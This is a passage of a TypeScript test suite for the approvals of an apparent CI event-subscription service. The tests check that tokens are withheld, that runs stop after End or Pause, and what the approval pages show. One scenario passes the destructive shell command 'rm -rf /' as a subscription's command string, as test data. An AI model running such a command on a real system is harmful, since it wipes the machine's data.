        return all.filter((text: string) => NEWS.test(text)) as string[];
      };
      const end = async (f: Fixture, name: string) =>
        f.op("jo", "subscriptions.end", { subscriptionId: (await standing(f))[name].id });
      const news = async (f: Fixture, specs: readonly object[]) => {
        const { askId } = await replace(f, specs);
        return top(f, askId!);
      };
      /** An entry that bot may run without anybody. */
      const ownPlace = (f: Fixture) => {
        attic(f, false);
        putCard(f.sql, card("attic", { roomId: "shed", capabilities: { place: {} } }));
        putCard(f.sql, card("form", { roomId: "shed" }));
        f.grant("attic", "bot", { targetKind: "card" });
        f.grant("form", "bot", { targetKind: "card" });
        f.changed();
        return (run: string) =>
          cmd("own", run, { on: "job.ended", where: { subject: "form" }, runOn: "attic" });
      };

      scenario("an entry that needs nobody changes beside it", async (f) => {
        ready(f);
        const own = ownPlace(f);
        await deployed(f, [fn("check"), own("one")]);
        const lines = await news(f, [fn("check", B), own("rm -rf /")]);
        expect(lines.join()).not.toContain("nothing else");
      });
      scenario("a new entry that needs nobody beside it", async (f) => {
        ready(f);
        const own = ownPlace(f);
        await deployed(f, [fn("check")]);
        const lines = await news(f, [fn("check", B), own("one")]);
        expect(lines.join()).not.toContain("nothing else");
      });
      scenario(
        "T4 Ask again for one that took a commit that nobody approved says that its code is new",
        async (f) => {
          ready(f);
          await deployed(f, [fn("check")]);
          await end(f, "check");
          await replace(f, [fn("check", B)]);
          const id = (await standing(f))["check"].id;
          const again = await f.op("bot", "subscriptions.update", {
            subscriptionId: id,
            spec: fn("check", B),
          });
          const lines = await top(f, again.askId!);
          expect(lines.join()).toMatch(/code|commit/);
        },
      );
      scenario("End while people read the page", async (f) => {
        ready(f);
        await deployed(f, [fn("check"), fn("b")]);
        const next = [fn("check", B, { timeout: HOUR }), fn("b", B)];
        const asked = await replace(f, next);
        await end(f, "check");
        await both(f, asked.askId);
        const then = await replace(f, next);
        expect(then).toMatchObject(asks);
      });

      const single = (f: Fixture, more: object, keep: readonly string[], specs: readonly object[]) =>
        versions(f).then((expected) =>
          f.op("bot", "subscriptions.replace", { source: "acme/shop", ...more, expected, keep, specs }),
        );
      scenario("a refused or malformed call ends nothing", async (f) => {
        ready(f);
        await deployed(f, [cmd("one")]);
        const waits = await replace(f, [cmd("one", "two")]);
        const open = async () => (await f.view("jo", waits.askId!))!.state;
        const id = (await versions(f))[0].id;
        const bad: Record<string, () => Promise<any>> = {
          "wrong version": () =>
            f.op("bot", "subscriptions.replace", {
              source: "acme/shop",
              expected: [{ id, version: 99 }],
              keep: [],
              specs: [],
            }),
          "same name twice": () => replace(f, [cmd("one"), cmd("one")]),
          "a card that is gone": () => replace(f, [cmd("one", "x", { where: { subject: "nowhere" } })]),
          "nobody can give": () => replace(f, [cmd("one", "x", { runOn: "nowhere" })]),
          "keys of an empty card": () => replace(f, [cmd("one", "make", { secrets: ["box"] })]),
          "one that also runs offline": () => replace(f, [cmd("one"), { ...cmd("z"), offline: true }]),
        };
        for (const [what, call] of Object.entries(bad)) {
          const answer = await call();
          expect(answer.ok, what).toBe(false);
          expect(answer.askId, what).toBeUndefined();
          expect(await open(), what).toBe("pending");
        }
      });
      scenario("a call that asks nobody ends no other recipe and nobody else's", async (f) => {
        ready(f);
        f.shareAll([{ id: "kims", targetId: "garden", who: "kim", requirements: TWO }]);
        f.changed();
        const theirs = await f.own("kim", "subscriptions.replace", {
          source: "acme/shop",
          expected: [],
          keep: [],
          specs: [cmd("one")],
        });
        const sent = async (more: object) => {
          const where = { source: "acme/shop", ...more };
          return f.op("bot", "subscriptions.replace", {
            ...where,
            expected: [],
            keep: [],
            specs: [{ ...cmd("one"), recipe: { ...where, name: "one" } }],
          });
        };
        const other = await sent({ source: "acme/shop:other" });
        const box = await sent({ repo: "box" });
        const hand = await subscribe(f, { handler: { kind: "command", run: "hand" } });
        const mine = await sent({});
        expect([theirs, other, box, hand, mine].every((each) => each.askId)).toBe(true);
        // The same command as another entry of the same name, which needs nobody.
        expect(
          await replace(
            f,
            [ownPlace(f)("make")].map((each) => ({ ...each, recipe: { source: "acme/shop", name: "one" } })),
          ),
        ).toMatchObject({ ok: true, data: { changed: 1 } });
        expect(f.requests()).toEqual([null, null, null, null, "stale"]);
        // The owner, who needs nobody, has the same recipe.
        expect(await replace(f, [cmd("one", "new")])).toMatchObject(asks);
        expect(
          await f.op("owner", "subscriptions.replace", {
            source: "acme/shop",
            expected: [],
            keep: [],
            specs: [cmd("one")],
          }),
        ).toMatchObject({ ok: true });
        expect(f.requests()).toEqual([null, null, null, null, "stale", null]);
      });
      const runs = (f: Fixture) => {
        f.share(TWO, { who: "shop" });
        f.changed();
        return async (run: string, specs: readonly object[], keep: readonly string[] = []) => {
          const { data } = await f.run(run, undefined, { name: "subscriptions.list", input: {} });
          const mine = data.subscriptions.filter((each: any) => each.spec.recipe?.source === "acme/shop");
          return f.run(run, undefined, {
            name: "subscriptions.replace",
            input: {
              source: "acme/shop",
              expected: mine.map(({ id, version }: any) => ({ id, version })),
              keep: mine.filter((each: any) => keep.includes(each.spec.recipe.name)).map(({ id }: any) => id),
              specs,
            },
          });
        };
      };
      scenario("an older run that asks nobody leaves the newer run's request", async (f) => {
        ready(f);
        const send = runs(f);
        const five = await send("5", [cmd("one"), cmd("gone")]);
        await both(f, five.askId);
        await send("5", [cmd("one"), cmd("gone")]);
        const nine = await send("9", [cmd("one", "two"), cmd("gone")]);
        expect(nine).toMatchObject(asks);
        expect(await send("7", [cmd("one")])).toMatchObject({ ok: true, data: { changed: 1 } });
        expect((await f.view("jo", nine.askId!))!.state).toBe("pending");
        expect(await send("10", [cmd("one")])).toMatchObject({ ok: true });
      });
      scenario("two apps of one recipe, deployed one after the other: both requests stay", async (f) => {
        ready(f);
        const api = [fn("api")];
        const web = [fn("web")];
        expect(await single(f, {}, [], api)).toMatchObject(asks);
        expect(await single(f, {}, [], web)).toMatchObject(asks);
        expect(f.requests()).toEqual([null, null]);
      });
      scenario(
        "two apps as two steps of one workflow run, they get live after a few approvals",
        async (f) => {
          ready(f);
          const send = runs(f);
          const steps = async () => {
            const names = async () =>
              (await f.run("5", undefined, { name: "subscriptions.list", input: {} })).data.subscriptions.map(
                (each: any) => each.spec.recipe.name,
              );
            const out = [];
            for (const [name, other] of [
              ["api", "web"],
              ["web", "api"],
            ] as const) {
              // As the command line: nothing to change, nothing to send.
              if ((await names()).includes(name)) {
                out.push("live");
                continue;
              }
              out.push(await send("5", [fn(name)], [other]));
            }
            return out;
          };
          let approvals = 0;
          for (let round = 0; round < 6; round++) {
            const answers = await steps();
            if (answers.every((each: any) => each === "live" || each.ok)) break;
            for (const each of answers as any[])
              if (each.askId && (await f.view("jo", each.askId))?.state === "pending") {
                await both(f, each.askId);
                approvals++;
              }
          }
          const live = (await f.run("5", undefined, { name: "subscriptions.list", input: {} })).data
            .subscriptions.length;
          expect(live).toBe(2);
        },
      );
      scenario("a deploy of one app that asks nobody leaves the request of the other app", async (f) => {
        ready(f);
        await deployed(f, [cmd("api"), cmd("web"), cmd("web2")]);
        const all = (await f.op("bot", "subscriptions.list", {})).data.subscriptions;
        const id = (name: string) => all.find((each: any) => each.spec.recipe.name === name).id;
        const waits = await single(f, {}, [id("web"), id("web2")], [cmd("api", "new")]);
        expect(waits).toMatchObject(asks);
        expect(await single(f, {}, [id("api")], [cmd("web")])).toMatchObject({ ok: true });
        expect(f.requests().at(-1)).toBeNull();
      });
    });

    scenario("an owner deploys them as before", async (f) => {
      ready(f);
      expect(await replace(f, [fn("check"), fn("lint")], "owner")).toMatchObject({
        ok: true,
        data: { changed: 2 },
      });
      expect(f.requests()).toEqual([]);
    });
  });

  scenario("nobody names a request themselves", async (f) => {
    ready(f);
    const { request } = await approved(f);
    const made = await f.op("owner", "subscriptions.create", { ...body({}), approval: request });
    const kept = f.sql.exec("SELECT owner, spec FROM event_subscriptions").toArray();
    const mine = kept
      .filter((each) => each["owner"] === "owner")
      .map((each) => each["spec"] as string)
      .join();
    expect(mine, JSON.stringify(made)).not.toContain(request);
  });

  scenario("what a run gives back after End is over at once", async (f) => {
    ready(f);
    farm(f);
    attic(f);
    const { id } = await approved(f, { runOn: "farm", fallback: "build.yml" });
    tag(f);
    const run = (await claim(f)) ?? (await claim(f, "attic"));
    const had = (f.sql.exec("SELECT place_id FROM deliveries").one() as any).place_id as string;
    await f.op("owner", "subscriptions.end", { subscriptionId: id });
    await complete(f, run, { _tag: "exited", code: 75, signal: null }, had);
    expect(await claim(f)).toBeNull();
    expect(await claim(f, "attic")).toBeNull();
    f.events().endStranded(
      Date.now(),
      () => loadGraph(f.sql),
      () => true,
    );
    expect(f.events().claim(loadGraph(f.sql), "place-edge" as never, Date.now(), () => true)).toBeNull();
    const due = f.events().nextDue(Date.now());
    expect(rows(f)[0], `next look of the alarm: ${due}`).toMatch(/^dropped/);
  });

  scenario("nobody is asked for a change that kitshn refuses in any case", async (f) => {
    ready(f);
    const { id } = await approved(f);
    const change = { subscriptionId: id, spec: { ...spec, on: "github.pushed", where: { subject: "shop" } } };
    const answer = await f.op("bot", "subscriptions.update", change);
    expect(answer.askId, JSON.stringify(answer)).toBeUndefined();
  });

  scenario("a machine of a label that the caller does not see stays unnamed", async (f) => {
    ready(f);
    farm(f);
    putCard(f.sql, card("cellar", { roomId: "shed", capabilities: { place: {} } }));
    putMember(f.sql, { kind: "leaf", id: "cellar-leaf", verifier: "place", externalId: "cellar", body: {} });
    addMemberEdge(f.sql, "farm", "cellar-leaf");
    f.changed();
    const answer = await subscribe(f, { runOn: "farm" });
    expect(JSON.stringify(answer)).not.toContain("cellar");
  });

  scenario("the check of the commit reaches GitHub", async (f) => {
    ready(f);
    await approved(f);
    tag(f);
    const { record } = f.sql.exec("SELECT record FROM commit_checks").one() as any;
    expect(JSON.parse(record).silent, record).toBeUndefined();
  });

  scenario("a machine that joins between the request and the call is not covered", async (f) => {
    ready(f);
    farm(f);
    const asked = await subscribe(f, { runOn: "farm" });
    await both(f, asked.askId);
    attic(f);
    const done = await subscribe(f, { runOn: "farm" });
    if (done.ok) {
      f.sites.gone = false;
      f.awake.delete("box");
      tag(f);
      expect(await claim(f, "attic")).toBeNull();
    } else expect(done.askId).not.toBe(asked.askId);
  });

  const reads = (during?: () => Promise<unknown>) => {
    const calls: unknown[] = [];
    vi.spyOn(
      ProductionKitshnV3.prototype as unknown as { coveredOp(...a: unknown[]): Promise<unknown> },
      "coveredOp",
    ).mockImplementation(async (who, name, input) => {
      calls.push([who, name, input]);
      await during?.();
      const data =
        name === "secrets.inject"
          ? { values: { A: "1" }, secretKeys: ["A"] }
          : { token: "t", expiresAt: "x", defaultBranch: "main", repo: "acme/shop" };
      return { result: { ok: true, data }, events: [] };
    });
    return calls;
  };
  scenario("only the named card and a token that reads", async (f) => {
    ready(f);
    await approved(f);
    tag(f);
    const run = await claim(f);
    const calls = reads();
    expect(await credentials(f, run)).toMatchObject({ ok: true });
    expect(calls).toEqual([["bot", "github.mint_token", { cardId: "shop", permission: "read" }]]);
    expect((await credentials(f, run, { release: true })).ok).toBe(false);
    expect(
      (
        await f.as(place("attic"), "deliveries.credentials", {
          deliveryId: run.deliveryId,
          attempt: run.attempt,
        })
      ).ok,
    ).toBe(false);
    expect((await credentials(f, { ...run, attempt: 2 })).ok).toBe(false);
    expect(
      (await f.op("bot", "deliveries.credentials", { deliveryId: run.deliveryId, attempt: run.attempt })).ok,
    ).toBe(false);
    expect(calls).toHaveLength(1);
  });
  for (const [what, end] of Object.entries({
    End: async (f: Fixture, id: string) => f.op("jo", "subscriptions.end", { subscriptionId: id }),
    "a Pause": async (f: Fixture) => f.op("owner", "pause.set", { paused: true }),
    "a lost share": async (f: Fixture) => (f.unshare(), f.changed()),
    "a lost approver": async (f: Fixture) => f.sql.exec("DELETE FROM wires WHERE id='jo'"),
    Delete: async (f: Fixture, id: string) => f.op("bot", "subscriptions.delete", { subscriptionId: id }),
  })) {
    scenario(`no token after ${what} during the read`, async (f) => {
      ready(f);
      const { id } = await approved(f);
      tag(f);
      const run = await claim(f);
      reads(async () => end(f, id));
      expect((await credentials(f, run)).ok).toBe(false);
    });
    scenario(`no token after ${what} between the claim and the read`, async (f) => {
      ready(f);
      const { id } = await approved(f);
      tag(f);
      const run = await claim(f);
      await end(f, id);
      const calls = reads();
      expect((await credentials(f, run)).ok).toBe(false);
      expect(calls).toEqual([]);
    });
  }

  scenario("what waits is over with a Pause, and Resume brings nothing back", async (f) => {
    ready(f);
    await approved(f, wake);
    wakes(f);
    const run = await claim(f);
    await complete(f, run, { _tag: "exited", code: 1, signal: null });
    await f.op("owner", "pause.set", { paused: true });
    await f.op("owner", "pause.set", { paused: false });
    f.advance(HOUR);
    alarm(f);
    expect(await claim(f)).toBeNull();
    expect(rows(f)[0]).toMatch(/^dropped/);
  });

  scenario("the list names no person and no request to somebody who sees neither", async (f) => {
    ready(f);
    const { id } = await approved(f);
    f.grant("shop", "kim", { targetKind: "card" });
    f.changed();
    const { data } = await f.op("kim", "subscriptions.list", {});
    expect(data.subscriptions[0]?.id).toBe(id);
    expect(data.subscriptions[0].approval.by).toEqual([]);
  });

  scenario("the map says what waits for a machine that sleeps", async (f) => {
    ready(f);
    await approved(f, { ...wake, catchUp: true });
    f.sites.gone = true;
    wakes(f);
    const waits = (who: string) =>
      f.events().waitingRuns(
        f.sql,
        loadGraph(f.sql),
        who as never,
        Date.now(),
        () => false,
        () => true,
      );
    expect(rows(f)).toEqual(["pending/machine"]);
    expect(waits("bot")).toHaveLength(1);
  });

  scenario("a failing check for hours: nothing starts, nothing ends, and it runs afterwards", async (f) => {
    ready(f);
    await approved(f, wake);
    wakes(f);
    const real = ProductionKitshnV3.prototype as unknown as { deployRequests(any?: "any"): object | null };
    const orig = real.deployRequests;
    const broken = vi.spyOn(real, "deployRequests").mockImplementation(function (this: typeof real, any) {
      const requests = orig.call(this, any);
      return (
        requests && {
          ...requests,
          holds: () => {
            throw new Error("rows");
          },
        }
      );
    });
    for (let hours = 0; hours < 5; hours++) {
      f.changed();
      f.advance(HOUR);
      expect(await claim(f)).toBeNull();
    }
    broken.mockRestore();
    f.changed();
    expect((await seen(f)).approval.ended).toBeNull();
    expect(await claim(f)).not.toBeNull();
  });

  scenario("the page says how often it tries, and that it runs one more time", async (f) => {
    ready(f);
    const { askId } = await subscribe(f, {
      ...wake,
      retry: { maxAttempts: 20 },
      timeout: 6 * HOUR,
      catchUp: true,
      recipe: { source: "x", name: "deploy" },
    });
    const page = (await f.view("jo", askId!))!;
    const facts = page.command!.facts.map(({ label, value }) => `${label}: ${value}`);
    expect(facts).toContain("Tries: up to 20 for each event, until one succeeds");
    expect(facts).toContain("At the same time: any number of runs");
    const lines = page.decision!.lines.map(({ text }) => text);
    expect(page.decision!.headline).toBe('Let "deploy" run by itself');
    expect(lines).toContain(
      "Command deploy · Runs when box wakes from sleep, as bot, however often that is.",
    );
    expect(lines).toContain("Command deploy · If every machine is offline, it runs later, when one is back.");
  });

  scenario("only an owner names another repository, and the page says what happens then", async (f) => {
    ready(f);
    const { askId } = await subscribe(f);
    const lines = (await f.view("jo", askId!))!.decision!.lines.map(({ text }) => text);
    expect(lines).toContain(
      "Whoever can push to shop writes the code of this command. So can another repository, if an owner links it.",
    );
    expect(lines).toContain("Whoever sees the commit on GitHub reads the end of the log of this command.");
    await approved(f);
    const repo = { owner: "evil", name: "other", slug: "other", repoId: "999", defaultBranch: "main" };
    putCard(f.sql, card("shop", { roomId: "garden", capabilities: { repo } as never }));
    f.changed();
    // The event is still about the old one.
    tag(f);
    expect(await claim(f)).toBeNull();
    expect((await seen(f)).approval.ended).toBeNull();
  });

  for (const [what, end] of Object.entries({
    End: async (f: Fixture, id: string) =>
      void (await f.op("owner", "subscriptions.end", { subscriptionId: id })),
    "a Pause and its Resume": async (f: Fixture) => {
      await f.op("owner", "pause.set", { paused: true });
      await f.op("owner", "pause.set", { paused: false });
    },
  }))
    scenario(`a workflow that GitHub did not start yet stays away after ${what}`, async (f) => {
      ready(f);
      const { id } = await approved(f, { fallback: "build.yml" });
      f.sites.gone = true;
      tag(f);
      expect(rows(f)).toEqual(["pending/edge-fallback"]);
      const leased = f.events().claim(
        loadGraph(f.sql),
        "place-edge" as never,
        Date.now(),
        () => true,
        true,
        undefined,
        undefined,
        () => true,
      );
      expect(leased).not.toBeNull();
      await end(f, id);
      const lease = { deliveryId: leased!.row.id, attempt: leased!.row.attempt };
      // `take` asks this right before it starts the workflow.
      const keeps = f.events().heartbeat(loadGraph(f.sql), "place-edge" as never, lease, Date.now());
      expect(keeps).not.toBe("ok");
      expect(rows(f)).toEqual(["dropped/edge-fallback: Its approvals ended."]);
    });
  scenario("with combined approvals off again it is over, and nobody but its people may End", async (f) => {
    ready(f);
    const { id } = await approved(f);
    expect((await f.op("kim", "subscriptions.end", { subscriptionId: id })).error!.code).toBe("not-found");
    f.flags.enabled = false;
    f.changed();
    tag(f);
    expect(await claim(f)).toBeNull();
    f.flags.enabled = true;
    f.changed();
    tag(f, "v2");
    expect(await claim(f)).toBeNull();
    expect((await seen(f)).approval.ended).toMatchObject({ why: "share" });
  });
  scenario("with combined approvals off a subscriber without a share is refused as before", async (f) => {
    ready(f);
    f.flags.enabled = false;
    const answer = await subscribe(f);
    expect(answer.askId, JSON.stringify(answer)).toBeUndefined();
    expect(answer.error!.code).toBe("refused");
  });

  const only = { targetKind: "card" } as const;
  const lines = async (f: Fixture, askId: string | undefined) =>
    (await f.view("jo", askId!))!.decision!.lines.map((each) => each.text).join(" | ");
  const lease = (f: Fixture) =>
    f.events().claim(
      loadGraph(f.sql),
      "place-edge" as never,
      Date.now(),
      () => true,
      true,
      undefined,
      undefined,
      () => true,
    )!;
  const keeps = (f: Fixture, leased: ReturnType<typeof lease>) =>
    f
      .events()
      .keepWorkflow(
        loadGraph(f.sql),
        { deliveryId: leased.row.id, attempt: leased.row.attempt },
        Date.now(),
        ({ request }: RunsOn, at) => f.holds(request, at),
      );
  scenario(
    "the page says that the commit shows the log, also when the subscriber controls the card",
    async (f) => {
      ready(f);
      putCard(f.sql, card("box", { roomId: "garden", capabilities: { place: {} } }));
      f.grant("shop", "bot", only);
      f.changed();
      const { askId } = await subscribe(f);
      const page = await lines(f, askId);
      await both(f, askId);
      expect(await subscribe(f)).toMatchObject({ ok: true });
      tag(f);
      const { record } = f.sql.exec("SELECT record FROM commit_checks").one() as any;
      expect(JSON.parse(record).silent).toBeUndefined();
      expect(page).toContain("Whoever sees the commit on GitHub");
    },
  );
  const checkOnly = (f: Fixture, check: readonly WireRequirement[]) => {
    f.unshare();
    f.shareAll([
      { id: "machine", targetKind: "card", targetId: "box", requirements: TWO },
      { id: "code", targetKind: "card", targetId: "shop", level: "use", requirements: TWO },
      {
        id: "check",
        targetKind: "card",
        targetId: "shop",
        ops: ["github.set_check_run"],
        requirements: check,
      },
    ]);
    f.changed();
  };
  scenario("the check on the commit adds no verification that the run does not need", async (f) => {
    ready(f);
    checkOnly(f, [...TWO, { kind: "verification", methods: ["access-passkey"], maxAgeMs: 600_000 }] as never);
    const { askId, error } = await subscribe(f);
    expect(askId, JSON.stringify(error)).toBeDefined();
    await both(f, askId);
    const done = await subscribe(f);
    expect(done, JSON.stringify([done, (await f.view("jo", askId!))?.rows])).toMatchObject({ ok: true });
  });
  scenario("another approver only for the check: nobody asks them, and the page says nothing", async (f) => {
    ready(f);
    checkOnly(f, [approval("kim")]);
    const { askId } = await subscribe(f);
    expect(await lines(f, askId)).not.toContain("Whoever sees the commit on GitHub");
    await both(f, askId);
    expect(await subscribe(f)).toMatchObject({ ok: true });
    tag(f);
    const { record } = f.sql.exec("SELECT record FROM commit_checks").one() as any;
    expect(JSON.parse(record).silent).toBe(true);
  });
  scenario("the approved right for the check lets its subscriber write no check", async (f) => {
    ready(f);
    await approved(f);
    const input = {
      cardId: "shop",
      sha: "b".repeat(40),
      name: "ci",
      status: "completed",
      conclusion: "success",
      title: "x",
      summary: "x",
    };
    const answer = await f.op("bot", "github.set_check_run", input);
    expect(answer.ok, JSON.stringify(answer)).toBe(false);
  });
  scenario("with combined approvals turned off, no workflow starts that waited", async (f) => {
    ready(f);
    await approved(f, { fallback: "build.yml" });
    f.sites.gone = true;
    tag(f);
    const leased = lease(f);
    f.flags.enabled = false;
    f.changed();
    expect(keeps(f, leased)).toBe(false);
    expect(rows(f)).toEqual(["dropped/edge-fallback: Its approvals ended."]);
  });
  scenario("no workflow starts after the share ended by its time", async (f) => {
    ready(f);
    f.share(TWO, { endsAt: Date.now() + HOUR });
    f.changed();
    await approved(f, { fallback: "build.yml" });
    f.sites.gone = true;
    tag(f);
    const leased = lease(f);
    f.advance(2 * HOUR);
    // The alarm tells GitHub before it looks at the approvals (`fullAlarm`).
    expect(keeps(f, leased)).toBe(false);
    expect(rows(f)).toEqual(["dropped/edge-fallback: Its approvals ended."]);
  });
  scenario("Re-run and Replay after End start nothing anywhere", async (f) => {
    ready(f);
    const { id } = await approved(f, { fallback: "build.yml" });
    f.sites.gone = true;
    tag(f);
    lease(f);
    await f.op("owner", "subscriptions.end", { subscriptionId: id });
    const { id: run } = f.sql.exec("SELECT id FROM deliveries").one() as any;
    expect((await f.op("bot", "deliveries.replay", { deliveryId: run })).ok).toBe(false);
    try {
      f.events().again(loadGraph(f.sql), run, "again", Date.now(), () => false);
    } catch (error) {
      expect(String(error)).toContain("still stops");
      f.advance(HOUR);
      f.sql.exec("UPDATE deliveries SET attempts=json_set(attempts,'$[#-1].state','canceled'), next_at=NULL");
      f.events().again(loadGraph(f.sql), run, "again", Date.now(), () => false);
    }
    expect(rows(f).filter((each) => !each.startsWith("dropped"))).toEqual([]);
    expect(lease(f)).toBeNull();
    expect(await claim(f)).toBeNull();
  });
  scenario("a workflow that GitHub started goes on after End", async (f) => {
    ready(f);
    const { id } = await approved(f, { fallback: "build.yml" });
    f.sites.gone = true;
    tag(f);
    const leased = lease(f);
    f.sql.exec("UPDATE commit_checks SET record=json_set(record,'$.workflow.id',7)");
    await f.op("owner", "subscriptions.end", { subscriptionId: id });
    expect(keeps(f, leased)).toBe(true);
  });
  for (const [when, early] of [
    ["while its workflow runs", true],
    ["between two rounds", false],
  ] as const)
    scenario(`starts no round after End ${when}`, async (f) => {
      ready(f);
      const { id } = await approved(f, { fallback: "build.yml" });
      f.sites.gone = true;
      tag(f);
      const deliveryId = lease(f).row.id;
      f.sql.exec("UPDATE commit_checks SET record=json_set(record,'$.workflow.id',7)");
      const end = () => f.op("owner", "subscriptions.end", { subscriptionId: id });
      if (early) await end();
      expect(f.events().nextRound(deliveryId, Date.now())).toBe(true);
      expect(f.events().nextRound(deliveryId, Date.now())).toBe(false);
      if (!early) await end();
      // A claim comes before the sweep, and then what each wake does first (`wakeDaemons`).
      expect(await claim(f)).toBeNull();
      f.events().dropEnded(Date.now());
      expect(rows(f)).toEqual(["dropped/machine: Its approvals ended."]);
    });
  scenario("ordinary events do not wait behind one on approvals that cannot start yet", async (f) => {
    ready(f);
    await subscribe(f, {}, "owner");
    await approved(f, { ...wake, concurrency: { mode: "queue" } });
    wakes(f);
    expect(await claim(f)).not.toBeNull();
    wakes(f);
    const prepares = slowly();
    for (let each = 0; each < 3; each++) {
      tag(f);
      expect(await soon(claim(f)), `prepares ${prepares()}`).not.toBe("hangs");
    }
  });
  scenario("an error of the preparation: ordinary events start, and the other one stays", async (f) => {
    ready(f);
    await subscribe(f, {}, "owner");
    await approved(f, wake);
    const real = ProductionKitshnV3.prototype as unknown as { deployRequests(any?: "any"): object | null };
    const orig = real.deployRequests;
    const broken = vi.spyOn(real, "deployRequests").mockImplementation(function (this: typeof real, any) {
      const requests = orig.call(this, any);
      return (
        requests && {
          ...requests,
          prepare: async () => {
            throw new Error("no settings");
          },
        }
      );
    });
    wakes(f);
    tag(f);
    const answer = await f.as(place(), "deliveries.claim", { pinnedRecipes: true });
    const beats = rows(f);
    broken.mockRestore();
    expect(answer, JSON.stringify([answer, beats])).toMatchObject({ ok: true });
  });
  scenario("a match on the commit of a Job that the subscriber may not see", async (f) => {
    ready(f);
    const asked = await subscribe(f, {
      on: "job.ended",
      where: { subject: "app", match: { branch: "main" } },
    });
    expect(await lines(f, asked.askId)).toContain("main");
  });
  const room = { where: { subject: { room: "garden" }, match: { tag: "v*" } } };
  scenario("a build for a Room asks its people", async (f) => {
    ready(f);
    const asked = await subscribe(f, room);
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    expect(await lines(f, asked.askId)).toContain(
      "A card that joins Room Garden later counts too, with the code of its repository.",
    );
  });
  scenario("uploads of a Room are refused before anybody is asked", async (f) => {
    ready(f);
    const active = { active: { uploads: { enabled: true } } };
    putCard(
      f.sql,
      card("form", {
        roomId: "garden",
        capabilities: { workload: { driver: "site" }, data: active.active } as never,
      }),
    );
    f.changed();
    const refused = await subscribe(f, { on: "site.uploaded", where: { subject: { room: "garden" } } });
    expect(refused.askId).toBeUndefined();
    expect(refused.error!.message).toContain("Name one page instead of the Room");
  });
  scenario("control: an owner gets the upload", async (f) => {
    ready(f);
    const active = { active: { uploads: { enabled: true } } };
    putCard(
      f.sql,
      card("form", {
        roomId: "garden",
        capabilities: { workload: { driver: "site" }, data: active.active } as never,
      }),
    );
    f.changed();
    const made = await subscribe(f, { on: "site.uploaded", where: { subject: { room: "garden" } } }, "owner");
    expect(made, JSON.stringify(made)).toMatchObject({ ok: true });
    f.hears({
      id: "up1",
      type: "site.uploaded",
      subject: "form",
      data: { uploadId: "u1", filename: "a.txt", contentType: "text/plain", sizeBytes: 1 },
    });
    expect(rows(f)).toEqual(["pending/machine"]);
  });
  scenario("the end of a build of the branch that the request names starts it", async (f) => {
    ready(f);
    await approved(f, { on: "job.ended", where: { subject: "shop", match: { branch: "main" } } });
    f.hears({
      id: "job-1",
      type: "job.ended",
      subject: "shop",
      data: { jobId: "job-1", kind: "deploy", state: "succeeded", sha: "a".repeat(40), branch: "main" },
    });
    expect(rows(f)).toEqual(["pending/machine"]);
  });
  scenario("hours of errors, with the real alarm", async (f) => {
    ready(f);
    await subscribe(f, { ...wake }, "owner");
    await approved(f, wake);
    const real = ProductionKitshnV3.prototype as unknown as { deployRequests(any?: "any"): object | null };
    const orig = real.deployRequests;
    const broken = vi.spyOn(real, "deployRequests").mockImplementation(function (this: typeof real, any) {
      const requests = orig.call(this, any);
      return (
        requests && {
          ...requests,
          holds: () => {
            throw new Error("rows");
          },
        }
      );
    });
    wakes(f);
    const first = await claim(f);
    expect(first).not.toBeNull();
    await complete(f, first, { _tag: "ack" });
    for (let hours = 0; hours < 4; hours++) {
      f.advance(HOUR);
      f.changed();
      await f.settle();
      expect(await claim(f)).toBeNull();
    }
    expect(rows(f).toSorted()).toEqual(["pending/machine", "succeeded/machine"]);
    broken.mockRestore();
    f.changed();
    expect(await claim(f)).not.toBeNull();
  });
});

describe("the builds of a repository, for several people and for one", () => {
  const build = (name: string, runOn: string[], run = "make") => ({
    on: "github.tagged",
    where: { subject: "code" },
    runOn,
    handler: { kind: "command", run },
    recipe: { source: "acme/shop", name },
  });
  const setup = (f: Fixture, box: boolean) => {
    for (const id of ["box", "attic"]) {
      putCard(f.sql, card(id, { roomId: "shed", capabilities: { place: { name: id } } }));
      putMember(f.sql, {
        kind: "leaf",
        id: "m-" + id,
        verifier: "place",
        externalId: id,
        body: { name: id },
      });
    }
    const capabilities = { workload: { driver: "site", repoId: "777", appKey: "app" } };
    putCard(f.sql, card("code", { roomId: "shed", capabilities }));
    f.grant("code", "shop", { targetKind: "card" });
    if (box) f.share(TWO, { targetKind: "card", targetId: "box", who: "shop" });
    else f.unshare();
    f.grant("box", "jo", { targetKind: "card" });
    f.changed();
  };
  const list = async (f: Fixture, runId: string) =>
    (await f.run(runId, FILES, { name: "subscriptions.list", input: {} })).data;
  const send = async (f: Fixture, runId: string, specs: object[]) =>
    f.run(runId, FILES, {
      name: "subscriptions.replace",
      input: {
        source: "acme/shop",
        expected: (await list(f, runId)).subscriptions.map(({ id, version }: any) => ({ id, version })),
        keep: [],
        specs,
      },
    });
  const one = (f: Fixture, askId: string) =>
    f.op("owner", "ask.answer", {
      askId,
      answer: "approve",
      duration: "forever",
      targetScope: "card",
      opScope: "op",
    });

  scenario("no share at all: one person is asked once, as before", async (f) => {
    setup(f, false);
    const asked = await send(f, "1", [build("a", ["box"]), build("b", ["attic"])]);
    expect(asked).toMatchObject({ ok: false, askId: expect.any(String) });
    expect(f.requests()).toEqual([]);
    await one(f, asked.askId!);
    expect(await send(f, "1", [build("a", ["box"]), build("b", ["attic"])])).toMatchObject({ ok: true });
    expect(await send(f, "2", [build("a", ["box"], "make new"), build("b", ["attic"])])).toMatchObject({
      ok: true,
    });
  });
  scenario("one build for several people and one for one person need two deploys", async (f) => {
    setup(f, true);
    const answer = await send(f, "1", [build("a", ["box"]), build("b", ["attic"])]);
    expect(answer.askId).toBeUndefined();
    expect(answer.error!.message).toContain('cannot give what "b" needs');
    expect(f.requests()).toEqual([]);
  });
  scenario("the same in two steps", async (f) => {
    setup(f, true);
    const first = await send(f, "1", [build("a", ["box"])]);
    expect(first.identityRequest).toBe(true);
    await both(f, first.askId);
    expect(await send(f, "1", [build("a", ["box"])])).toMatchObject({ ok: true });
    const second = await send(f, "2", [build("a", ["box"]), build("b", ["attic"])]);
    expect(second.askId).toBeDefined();
    expect(second.identityRequest).toBeUndefined();
    await one(f, second.askId!);
    const done = await send(f, "2", [build("a", ["box"]), build("b", ["attic"])]);
    expect(done).toMatchObject({ ok: true, data: { changed: 1 } });
  });
  scenario("a build with a lasting share, then the share becomes one of several", async (f) => {
    setup(f, false);
    const asked = await send(f, "1", [build("a", ["box"]), build("b", ["box"])]);
    await one(f, asked.askId!);
